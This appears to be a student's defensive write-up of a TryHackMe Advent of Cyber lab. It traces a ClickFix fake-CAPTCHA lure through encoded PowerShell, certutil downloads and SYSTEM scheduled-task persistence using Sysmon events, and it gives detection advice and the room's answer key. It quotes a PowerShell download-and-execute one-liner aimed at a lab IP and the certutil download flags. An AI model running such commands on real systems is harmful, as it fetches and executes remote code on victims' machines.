---
title: "Day 18: ClickFix and Living-Off-the-Land Detection"
description: "Trace ClickFix phishing, encoded PowerShell and LOLBin activity through Sysmon events to detect a living-off-the-land intrusion chain."
permalink: /day-18/
tags:
  - TryHackMe
  - Advent of Cyber 2026
  - Homemade
  - Living Off the Land
  - LOTL
  - LOLBins
  - ClickFix
  - PowerShell
  - Sysmon
  - Windows Security
  - SOC
  - Blue Team
  - Incident Response
---

# Day 18: ClickFix and Living-Off-the-Land Detection

## Learning focus

This challenge demonstrates how an apparently ordinary interaction can lead to encoded PowerShell and trusted Windows utilities. Sysmon context is used to distinguish the process chain from an unverified conclusion about intent.

<p align="center">
  <img src="https://img.shields.io/badge/TryHackMe-Advent%20of%20Cyber%202026-red?style=for-the-badge&logo=tryhackme" alt="TryHackMe Advent of Cyber 2026" />
  <img src="https://img.shields.io/badge/Day-18-blue?style=for-the-badge" alt="Day 18" />
  <img src="https://img.shields.io/badge/Status-Completed-brightgreen?style=for-the-badge" alt="Completed" />
</p>

**Platform:** TryHackMe  
**Event:** Advent of Cyber 2026  
**Day:** 18  
**Room:** Homemade  
**Category:** Windows Security · Living Off the Land · Sysmon · SOC Investigation  
**Primary Evidence:** `task3-logs.evtx`, `task4-logs.evtx`, `task5-logs.evtx`  
**Primary Focus:** ClickFix, LOLBin abuse, process and network event correlation, scheduled-task persistence  
**Room Status:** ✅ Completed — 100%

---

## 🎥 Day 18 — Video Walkthrough

Watch my Advent of Cyber 2026 Day 18 walkthrough on YouTube.

<p align="center">
  <a href="https://youtu.be/iGvqbWFS1eE">
    <img
      src="https://img.youtube.com/vi/iGvqbWFS1eE/maxresdefault.jpg"
      alt="TryHackMe Advent of Cyber 2026 Day 18 — Homemade | Living Off the Land Attacks"
      width="800"
    />
  </a>
</p>

<p align="center">
  <a href="https://youtu.be/iGvqbWFS1eE">
    ▶️ Watch the Complete Video on YouTube
  </a>
</p>

---

## 📌 1. Introduction

In Day 18 of TryHackMe Advent of Cyber 2026, I investigated a Living Off the Land (LOTL) attack against a Wareville Power Grid workstation.

An EDR alert reported unusual outbound network activity from **`WAREVILLE-DSKTP-007`**, a workstation assigned to Marge Reeves, a control-room technician. The incident was unusual because no related antivirus alert had appeared before the network alert.

The room explains that the GET Bandits abused legitimate Windows tools rather than relying only on custom malware. The investigation required working backwards through the logs to reconstruct how the attacker gained execution, downloaded a second-stage executable, and established persistence.

The investigation covered:

- Living Off the Land attacks and LOLBins.
- ClickFix and fake-CAPTCHA social engineering.
- Base64-encoded PowerShell command analysis.
- Sysmon process-creation and network-connection events.
- `certutil.exe` abuse to download a file.
- Sysmon file-creation events.
- Scheduled-task persistence through `schtasks.exe`.

This room demonstrates why SOC analysts must investigate **how a trusted Windows utility is being used**, rather than deciding whether activity is safe based only on the executable name.

## 🎯 2. Learning Objectives

By completing this room, I practised how to:

- Explain Living Off the Land and identify common LOLBins.
- Recognise a ClickFix social-engineering flow.
- Investigate suspicious PowerShell execution in Sysmon.
- Decode a Base64 PowerShell command using UTF-16LE.
- Correlate a process-creation event with a network-connection event.
- Identify `certutil.exe` being used to download a file.
- Use a file-creation event to confirm where a downloaded file was written.
- Recognise scheduled-task creation as a persistence technique.
- Reconstruct an attack chain from multiple event-log files.

---

## 🖥️ 3. Lab Environment and Evidence

| Detail | Information |
|---|---|
| Platform | TryHackMe |
| Event | Advent of Cyber 2026 |
| Challenge | Day 18 |
| Room | Homemade |
| Scenario workstation | `WAREVILLE-DSKTP-007` |
| User in the scenario | Marge Reeves |
| Investigation type | Windows endpoint and Sysmon log analysis |
| Main tools | Windows Event Viewer, Sysmon logs, CyberChef |
| Room progress | 100% |

### Evidence files

| File | Main event types | Investigation purpose |
|---|---|---|
| `task3-logs.evtx` | Sysmon Event IDs 1 and 3 | Investigate initial PowerShell execution and its network connection |
| `task4-logs.evtx` | Sysmon Event IDs 1, 3 and 11 | Investigate `certutil.exe`, its network activity, and the downloaded file |
| `task5-logs.evtx` | Sysmon Event ID 1 | Investigate scheduled-task creation and persistence |

The lab machine's IP address was dynamically assigned by TryHackMe and is not treated as a permanent indicator in this write-up.

---

## 🧭 4. Task 1 — Introduction

### Incident scenario

McSkidy is working from the SOC hall when an EDR alert reports unusual outbound network activity from `WAREVILLE-DSKTP-007`.

The workstation belongs to Marge Reeves, a control-room technician. The room's story explains that the GET Bandits used legitimate Windows utilities to keep their activity blended in with normal administration and avoid triggering the antivirus alerts expected from a conventional malware drop.

The investigation starts from the endpoint logs and moves backwards through the attack stages.

**Task 1:** ✅ Completed.

---

## 🌱 5. Task 2 — Living Off the Land

### 5.1 What Is Living Off the Land?

**Living Off the Land (LOTL)** is an attack approach in which an attacker misuses legitimate tools already available on a system to perform malicious actions.

On Windows, many of these tools are referred to as **LOLBins — Living Off the Land Binaries**.

Examples discussed in the room include PowerShell, Command Prompt, Scheduled Tasks, `certutil.exe`, and `rundll32.exe`.

The important distinction is that the tool itself can be legitimate. The command line, parent process, execution context, destination, and surrounding behaviour determine whether its use is suspicious.

### 5.2 Why Attackers Abuse LOLBins

The room explains several reasons LOTL is effective:

| Reason | Why it matters |
|---|---|
| Trusted software | Windows utilities are often signed by Microsoft and commonly used by administrators. |
| Signature-based antivirus limitations | A legitimate binary may not match a known-malicious file signature. |
| Normal administrative activity | The same utilities may appear in everyday system administration. |
| Less conventional file evidence | Some techniques execute content in memory rather than first saving a script or executable. |

LOTL does **not** mean that an attack is invisible. It means defenders need to identify unusual behaviour performed by trusted programs.

### 5.3 LOLBAS and GTFOBins

The room introduces two useful references:

- **LOLBAS:** A project cataloguing Windows binaries and their documented abuse techniques.
- **GTFOBins:** A corresponding reference for Unix/Linux binaries that can be abused in security contexts.

**Task 2 question:** What is the name of the project that catalogs known Windows LOLBins and their documented abuse techniques?

**Correct answer:**

```text
LOLBAS
```

**Task 2:** ✅ Completed.

---

## 🎣 6. Task 3 — From Phishing to LOTL Execution

### 6.1 The ClickFix Scenario

The initial access method begins with a phishing email about a supposed **Winter Paid Leave Program**.

Marge is directed to a fake Wareville Paid Leave Claim Portal. The page displays a CAPTCHA-style checkbox labelled **“Verify you are human.”**

Clicking the checkbox does not perform a normal CAPTCHA check. Instead, JavaScript silently copies a PowerShell command to the clipboard and changes the page to show additional instructions.

The victim is then told to:

1. Open the Windows Run dialog with `Win + R`.
2. Paste the command copied to the clipboard.
3. Execute the command.

This is a **ClickFix** technique: the attacker persuades the victim to run a command manually under their own user context.

The room also notes that Marge uses an Administrator account for daily work. This increases the potential impact of the command running in her session.

### 6.2 Investigating `task3-logs.evtx`

Open the following file on the Windows lab desktop:

```text
task3-logs.evtx
```

The room directs the investigation to two Sysmon event types:

| Event ID | Event type | What it helps establish |
|---|---|---|
| 1 | Process Create | Which process started, its parent, and its command line |
| 3 | Network Connect | Whether the process made an outbound network connection |

### 6.3 Sysmon Event ID 1 — Process Creation

The process-creation record shows PowerShell being launched by Windows Explorer.

```text
Parent process: explorer.exe
Child process:  powershell.exe
```

This parent-child relationship is consistent with a command being launched from the Windows user interface. In this incident, it supports the ClickFix explanation because the victim was instructed to use the Run dialog.

The PowerShell command line contains an encoded command. The room highlights suspicious options such as:

| Argument | Meaning in this investigation |
|---|---|
| `-EncodedCommand` / `-enc` / `-ec` | Supplies a Base64-encoded PowerShell command. |
| `-w hidden` | Starts PowerShell with a hidden window. |
| `-nop` | Prevents the PowerShell profile from being loaded. |

These options are not automatically malicious in every situation. Their presence should be investigated in context, especially when paired with an unexpected parent process and outbound network activity.

### 6.4 Decode the Base64 PowerShell Command

The room recommends decoding the command with CyberChef using:

1. `From Base64`
2. `Decode Text`
3. Text encoding: **UTF-16LE (1200)**

The decoded command shown by the room is:

```powershell
IEX (New-Object Net.WebClient).DownloadString('hxxp://179[.]197[.]236[.]7/update.ps1')
```

The URL is deliberately defanged in the room's material.

### 6.5 Understand the Command

| Component | Purpose |
|---|---|
| `New-Object Net.WebClient` | Creates a .NET WebClient object for web communication. |
| `DownloadString(...)` | Retrieves remote content as a string. |
| `IEX` | Alias for `Invoke-Expression`; executes the supplied expression. |

The command downloads `update.ps1` and passes the returned content to `IEX` for execution. This is a download-and-execute pattern that can run the script directly in memory rather than first saving the script as a normal file.

### 6.6 Sysmon Event ID 3 — Network Connection

Next, inspect the Event ID 3 record associated with the PowerShell process.

This event is used to validate that PowerShell made a network connection to the remote server specified in the decoded command.

**Defanged URL from the room:**

```text
hxxp://179[.]197[.]236[.]7/update.ps1
```

**Readable address components:**

```text
Host: 179.197.236.7
Path: /update.ps1
```

The room's explanation says the Event ID 3 record confirms the network connection made by the PowerShell process.

### 6.7 Task 3 — Final Answers

| Question | Correct answer |
|---|---|
| Which process is the parent of `powershell.exe`? | `explorer.exe` |
| What URL does the script attempt to download from? | `http://179.197.236.7/update.ps1` |
| Which PowerShell command runs the downloaded script directly in memory? | `IEX` |

**Task 3:** ✅ Completed.

### 6.8 Key Investigation Takeaways

- A fake CAPTCHA can be used to persuade a victim to execute a command.
- `explorer.exe` spawning PowerShell is not automatically malicious, but it should be investigated when the command line is encoded and network activity follows.
- Base64 is an encoding format, not encryption.
- Hidden execution and profile-suppression arguments can be suspicious in the right context.
- Correlating Event ID 1 with Event ID 3 connects process execution to network activity.

---

## 📥 7. Task 4 — Downloading the Malicious Executable

### 7.1 Abuse of `certutil.exe`

The first-stage `update.ps1` script has the job of downloading the next stage of the attack.

The room explains that the attackers use another LOLBin:

```text
certutil.exe
```

`certutil.exe` is a native Windows certificate utility. Its URL-cache functionality can also be used to retrieve files, which makes it useful to attackers who want to misuse a built-in Windows program instead of introducing a separate download utility.

### 7.2 Other Download-Capable LOLBins Mentioned in the Room

| Utility | General purpose described in the room |
|---|---|
| `bitsadmin.exe` | Manages background file transfers. |
| `curl.exe` | Transfers data to and from URLs. |
| `mshta.exe` | Runs HTML Application files and can retrieve remote content. |
| `certutil.exe` | Works with certificates and can retrieve files through URL-cache functionality. |

The presence of one of these utilities is not enough to declare an incident. Investigate its arguments, parent process, network destination, and resulting file activity.

### 7.3 Investigating `task4-logs.evtx`

Open:

```text
task4-logs.evtx
```

The room identifies three relevant Sysmon event types:

| Event ID | Event type | Investigation purpose |
|---|---|---|
| 1 | Process Create | Identify `certutil.exe` execution and its arguments. |
| 3 | Network Connect | Check the network connection associated with the process. |
| 11 | File Create | Confirm the file written to the workstation. |

### 7.4 Event ID 1 — Identify the certutil Arguments

Inspect the process-creation record for `certutil.exe` and its command line.

The flag combination being abused is:

```text
-urlcache -split -f
```

This is the accepted answer for the room's question about the certutil flags used to download a file rather than simply cache a certificate.

### 7.5 Event ID 3 — Correlate the Network Activity

The next step is to inspect the network-connection record associated with the same process.

Correlating the process ID and image with the connection helps establish that the `certutil.exe` process initiated network activity as part of the download sequence.

### 7.6 Event ID 11 — Confirm the Downloaded File

The final step is to inspect the Sysmon file-creation event.

The important field is:

```text
TargetFilename
```

The room confirms that the executable was written to:

```text
C:\Windows\stage2.exe
```

This provides file-system evidence that the second-stage executable was created on the workstation.

### 7.7 Task 4 — Final Answers

| Question | Correct answer |
|---|---|
| What certutil flag combination is being abused? | `-urlcache -split -f` |
| Where is the file written to disk? | `C:\Windows\stage2.exe` |

**Task 4:** ✅ Completed.

### 7.8 Key Investigation Takeaways

- `certutil.exe` is a legitimate Windows utility, but its use to retrieve an unexpected executable is suspicious.
- Event ID 1 identifies the process and its command line.
- Event ID 3 provides network-connection evidence.
- Event ID 11 confirms the file created on disk.
- The strongest conclusion comes from correlating process, network, and file events rather than relying on the process name alone.

---

## 🔐 8. Task 5 — Keeping Access

### 8.1 Scheduled Tasks as a Persistence Mechanism

After staging `stage2.exe` in `C:\Windows\`, the GET Bandits need the executable to be launched again after events such as a reboot or a cleanup attempt.

The room explains that they establish persistence by registering a scheduled task.

Windows Scheduled Tasks are a normal administrative feature used to run jobs at configured times or in response to triggers. Attackers can abuse this functionality to make a malicious program run automatically.

### 8.2 The Native Windows Utility

The utility used in this stage is:

```text
schtasks.exe
```

`schtasks.exe` is the native Windows command-line utility for creating, querying, changing, and deleting scheduled tasks.

### 8.3 Investigating `task5-logs.evtx`

Open:

```text
task5-logs.evtx
```

The room instructs us to filter the logs for:

```text
Event ID 1 — Process Create
```

Inspect process-creation activity to identify the command used to register the scheduled task.

The room explains that the task name resembles a legitimate Windows Update process and is configured to run whenever a user logs on.

### 8.4 Scheduled Task Execution Context

The accepted execution context is:

```text
SYSTEM
```

`SYSTEM` is a built-in Windows security identity with extensive local privileges. A task configured to run under this context can have significantly greater access than a standard user process.

The exact scheduled-task name and complete creation command are not reproduced here because they were not included in the room details captured during this walkthrough.

### 8.5 Task 5 — Final Answers

| Question | Correct answer |
|---|---|
| What native Windows utility establishes persistence? | `schtasks.exe` |
| What user context does the scheduled task run as? | `SYSTEM` |
| Further information question | No answer needed |

**Task 5:** ✅ Completed.

### 8.6 Key Investigation Takeaways

- Scheduled Tasks are legitimate Windows functionality and are commonly used by administrators.
- Unexpected task creation should be investigated, particularly when it follows a suspicious executable download.
- Task triggers such as user logon can provide recurring execution.
- The task's action, trigger, principal, and execution context are all important evidence.
- A task name that resembles a Windows component should not be trusted without verifying its configuration and behaviour.

---

## 🧬 9. Complete Attack-Chain Reconstruction

The room's evidence supports the following high-level sequence:

```mermaid
flowchart TD
    A[Phishing email: Winter Paid Leave Program]
    B[Fake Paid Leave Claim Portal]
    C[ClickFix fake CAPTCHA]
    D[PowerShell command copied to clipboard]
    E[Victim pastes command through Win + R]
    F[explorer.exe launches powershell.exe]
    G[Base64-encoded PowerShell command]
    H[IEX and DownloadString retrieve update.ps1]
    I[PowerShell network connection]
    J[certutil.exe is used to download stage two]
    K[C:\Windows\stage2.exe is created]
    L[schtasks.exe registers a scheduled task]
    M[Task is triggered at user logon]
    N[Task runs as SYSTEM]

    A --> B --> C --> D --> E
    E --> F --> G --> H --> I
    I --> J --> K --> L --> M --> N
```

### Attack stages and evidence

| Stage | Activity | Evidence / utility |
|---|---|---|
| Initial lure | Winter Paid Leave phishing message | Room scenario |
| Social engineering | Fake CAPTCHA and paste-and-run instructions | ClickFix page |
| Initial execution | Explorer starts PowerShell | Sysmon Event ID 1 |
| Obfuscated command | Base64-encoded PowerShell | Process command line |
| First-stage retrieval | `DownloadString()` retrieves `update.ps1` | Decoded command and Event ID 3 |
| In-memory execution | `IEX` executes returned script content | Decoded PowerShell command |
| Second-stage retrieval | `certutil.exe` with `-urlcache -split -f` | `task4-logs.evtx`, Event IDs 1 and 3 |
| File creation | `stage2.exe` written to `C:\Windows\` | Event ID 11 |
| Persistence | Scheduled task registered | `task5-logs.evtx`, Event ID 1 |
| Recurring execution | Task runs at user logon as `SYSTEM` | Scheduled-task configuration described in the room |

**Important distinction:** The first-stage PowerShell content is retrieved and executed in memory. The later stage is different: `stage2.exe` is explicitly written to `C:\Windows\`. The incident therefore includes both in-memory script execution and an on-disk executable.

---

## 🧾 10. Sysmon Event ID Reference

The room uses three Sysmon event types to reconstruct the attack.

| Event ID | Event name | How it was used in this room |
|---|---|---|
| 1 | Process Create | Identify PowerShell, certutil, and scheduled-task process execution. |
| 3 | Network Connect | Correlate suspicious processes with outbound connections. |
| 11 | File Create | Confirm the second-stage executable was written to disk. |

### Event ID 1 — Process Create

Useful details to examine in a process-creation record include:

- Process image and executable name.
- Command line and arguments.
- Parent process image.
- Process ID and parent process ID.
- User context, where present in the event data.

For this investigation, the parent-child relationship `explorer.exe` → `powershell.exe` and the encoded PowerShell command were important findings.

### Event ID 3 — Network Connect

Useful details include the process associated with the connection and the local and remote network endpoints. Correlate the event with the process-creation record rather than treating an IP address by itself as proof of malicious activity.

### Event ID 11 — File Create

The `TargetFilename` field identifies the path of the file created. In this room, it confirms:

```text
C:\Windows\stage2.exe
```

---

## 🚩 11. Indicators and Investigation Artifacts

The following values were directly shown or confirmed in the room walkthrough.

| Indicator | Value | Context |
|---|---|---|
| Workstation | `WAREVILLE-DSKTP-007` | Endpoint under investigation |
| User | Marge Reeves | Workstation owner in the scenario |
| First-stage script | `update.ps1` | PowerShell content retrieved from the remote server |
| Defanged first-stage URL | `hxxp://179[.]197[.]236[.]7/update.ps1` | URL shown in the room |
| Decoded execution command | `IEX` | Executes the downloaded PowerShell content |
| Second-stage utility | `certutil.exe` | LOLBin abused for file download |
| certutil arguments | `-urlcache -split -f` | Download flag combination accepted by the room |
| Downloaded file | `stage2.exe` | Second-stage executable |
| File location | `C:\Windows\stage2.exe` | Confirmed by Sysmon Event ID 11 |
| Persistence utility | `schtasks.exe` | Scheduled-task creation |
| Task execution context | `SYSTEM` | Accepted answer for the scheduled task |

The first-stage URL is kept defanged in the evidence table. No file hash, exact task name, or complete scheduled-task command was provided in the material captured for this write-up, so those values are not invented here.

---

## 🛡️ 12. SOC Analyst L1 — Detection and Response

This room is directly relevant to endpoint monitoring and SOC alert investigation. It shows why process context and event correlation are essential when attackers abuse trusted Windows utilities.

### 12.1 Detect ClickFix-Style Execution

Potential investigation signals include:

- A user launching PowerShell after visiting an untrusted website.
- `explorer.exe` starting PowerShell with an unusual command line.
- Encoded PowerShell arguments.
- Hidden PowerShell windows.
- Network access immediately after PowerShell starts.

A SOC analyst should correlate endpoint telemetry, user reports, browser activity where available, process ancestry, and network events.

### 12.2 Detect Suspicious PowerShell

Investigate combinations such as:

- Encoded command arguments.
- Hidden execution options.
- Unexpected use of `DownloadString()`.
- `IEX` receiving content from a remote source.
- A user-facing application spawning PowerShell unexpectedly.

These are investigation leads, not standalone proof. Administrators and management tools can use PowerShell legitimately, so the analyst must validate the command, parent process, user, host role, and timing.

### 12.3 Detect certutil Download Abuse

Monitor for `certutil.exe` with unusual URL-cache arguments, especially when:

- The parent process is unexpected.
- The destination is an unfamiliar external host.
- A network connection follows process creation.
- A new executable appears in a system directory or another unusual location.

Correlate Event IDs 1, 3, and 11 to build a stronger finding.

### 12.4 Detect Scheduled-Task Persistence

Investigate:

- New scheduled tasks created outside approved software deployment or administration activity.
- Task names that imitate Windows components or update services.
- Tasks triggered at logon or startup.
- Task actions that run executables from unusual directories.
- Tasks running under highly privileged identities such as `SYSTEM`.

Validate the task's action, trigger, principal, and file path rather than relying on its display name.

### 12.5 Recommended Incident Response Workflow

1. Preserve the relevant `.evtx` files and record the host and time range.
2. Identify the initial suspicious process and inspect its full command line.
3. Establish the parent-child process relationship.
4. Decode encoded commands in a controlled analysis workflow.
5. Correlate process creation with network-connection events.
6. Identify files created by the suspicious process and verify their paths.
7. Investigate scheduled tasks and other persistence locations.
8. Determine the user and privilege context involved.
9. Scope other potentially affected endpoints and accounts.
10. Contain and remediate according to the organisation's incident-response process.
11. Preserve evidence and document the timeline, indicators, and decisions.

### 12.6 Defensive Recommendations

| Control | Defensive value |
|---|---|
| PowerShell logging and command-line telemetry | Improves visibility into suspicious script execution. |
| Sysmon process and network monitoring | Helps correlate process activity with network behaviour. |
| EDR behavioural detections | Can identify suspicious use of trusted utilities. |
| Application control | Reduces execution opportunities for unapproved code and scripts. |
| Least-privilege user accounts | Limits the impact of commands run from a user's session. |
| User awareness training | Helps users recognise fake CAPTCHA and paste-and-run instructions. |
| Scheduled-task auditing | Helps identify unexpected persistence mechanisms. |
| Centralised event collection | Supports correlation and investigation across endpoints. |

---

## 🧰 13. Tools and Commands Reference

| Tool / Artifact | Purpose in this investigation |
|---|---|
| Windows Event Viewer | Open and filter the `.evtx` evidence files. |
| Sysmon | Record process, network, and file-system telemetry. |
| CyberChef | Decode the Base64 command and interpret it as UTF-16LE. |
| PowerShell | Legitimate Windows shell abused in the attack. |
| `certutil.exe` | Legitimate Windows utility abused to download the second-stage file. |
| `schtasks.exe` | Native Windows utility used to register persistence. |
| `task3-logs.evtx` | Initial PowerShell execution and network evidence. |
| `task4-logs.evtx` | certutil execution, network, and file-creation evidence. |
| `task5-logs.evtx` | Scheduled-task creation evidence. |

### CyberChef decoding recipe

```text
From Base64
    ↓
Decode Text (UTF-16LE / 1200)
```

The decoded result shown in the room was:

```powershell
IEX (New-Object Net.WebClient).DownloadString('hxxp://179[.]197[.]236[.]7/update.ps1')
```

### Event-log investigation checklist

```text
[ ] Open task3-logs.evtx
[ ] Review Sysmon Event ID 1
[ ] Identify explorer.exe as the parent of powershell.exe
[ ] Decode the Base64 command as UTF-16LE
[ ] Review Sysmon Event ID 3
[ ] Open task4-logs.evtx
[ ] Identify certutil.exe and its arguments in Event ID 1
[ ] Correlate the network activity in Event ID 3
[ ] Confirm C:\Windows\stage2.exe in Event ID 11
[ ] Open task5-logs.evtx
[ ] Filter for Sysmon Event ID 1
[ ] Identify schtasks.exe and inspect task configuration
[ ] Confirm the SYSTEM execution context
```

---

## 🧠 14. Key Takeaways

1. Living Off the Land attacks abuse legitimate operating-system utilities rather than relying exclusively on custom tools.
2. LOLBAS is a useful reference for Windows binaries and their documented abuse techniques.
3. ClickFix manipulates users into executing commands themselves.
4. Base64-encoded PowerShell commands can be decoded and inspected; Base64 is not encryption.
5. `IEX` is an alias for `Invoke-Expression` and can execute downloaded script content.
6. Sysmon Event ID 1 helps reconstruct process execution and parent-child relationships.
7. Sysmon Event ID 3 helps correlate processes with network activity.
8. `certutil.exe` can be abused to retrieve files using `-urlcache -split -f`.
9. Sysmon Event ID 11 can confirm the destination path of a created file.
10. `schtasks.exe` can be abused to establish persistence.
11. A scheduled task running as `SYSTEM` has a high-privilege execution context.
12. Detecting behaviour and correlating multiple events is more reliable than trusting a binary's name or signature.

---

## ✅ 15. Complete Room Answer Summary

All answers below were accepted by TryHackMe during the completed room.

| Task | Question | Accepted answer |
|---|---|---|
| Task 2 | Project cataloguing Windows LOLBins | `LOLBAS` |
| Task 3 | Parent process of `powershell.exe` | `explorer.exe` |
| Task 3 | URL used to retrieve the first-stage script | `http://179.197.236.7/update.ps1` |
| Task 3 | Command used to execute the downloaded script in memory | `IEX` |
| Task 4 | certutil download flag combination | `-urlcache -split -f` |
| Task 4 | Destination of the downloaded executable | `C:\Windows\stage2.exe` |
| Task 5 | Native utility used to establish persistence | `schtasks.exe` |
| Task 5 | Scheduled-task execution context | `SYSTEM` |

<p align="center">
  <img src="https://img.shields.io/badge/Room%20Progress-100%25-brightgreen?style=for-the-badge" alt="Room Progress 100%" />
  <img src="https://img.shields.io/badge/Tasks-5%2F5-success?style=for-the-badge" alt="Five tasks completed" />
  <img src="https://img.shields.io/badge/Focus-Windows%20LOTL%20Investigation-blue?style=for-the-badge" alt="Windows LOTL investigation" />
</p>

**Room Status:** ✅ Completed — 100%

---

## 📚 16. References and Further Learning

- [TryHackMe — Homemade](https://tryhackme.com/)
- [LOLBAS Project](https://lolbas-project.github.io/)
- [GTFOBins](https://gtfobins.github.io/)
- [Microsoft Sysmon Documentation](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon)
- [Microsoft PowerShell Documentation](https://learn.microsoft.com/en-us/powershell/)
- [Microsoft Task Scheduler Documentation](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-scheduler-start-page)

### Related TryHackMe learning

- [Advent of Cyber 2026 — Day 16: Footprints in the Snow](../day-16/index.md)
- [Advent of Cyber 2026 — Day 17: Unwrap the Evidence](../day-17/index.md)
- [Metasploit: The Basics](https://tryhackme.com/)
- [Pyramid of Pain](https://tryhackme.com/)

---

## ⚠️ Disclaimer

This walkthrough documents an educational investigation performed in the authorised TryHackMe Advent of Cyber lab environment.

The first-stage URL is reproduced in defanged form where shown in the room. No attempt is made to connect to the infrastructure. The write-up does not include original lab evidence files, credentials, or restricted materials.

All techniques are documented for cybersecurity education, defensive analysis, and authorised testing only.

---

<p align="center">
  <b>🎄 TryHackMe Advent of Cyber 2026 — Day 18: Homemade</b>
  <br />
  Living Off the Land · ClickFix · PowerShell · Sysmon · Windows Persistence
  <br />
  Keep Learning. Keep Investigating. Keep Securing. 🔐
</p>

<p align="center">
  #TryHackMe #AdventOfCyber2026 #Homemade #LivingOffTheLand #LOTL #LOLBAS #ClickFix #PowerShell #Sysmon #WindowsSecurity #SOCAnalyst #BlueTeam #IncidentResponse #CyberSecurity
</p>

---

## Related write-ups

[Day 17 write-up](../day-17/index.md) · [Advent of Cyber homepage](../index.md) · [Day 19 write-up](../day-19/index.md)
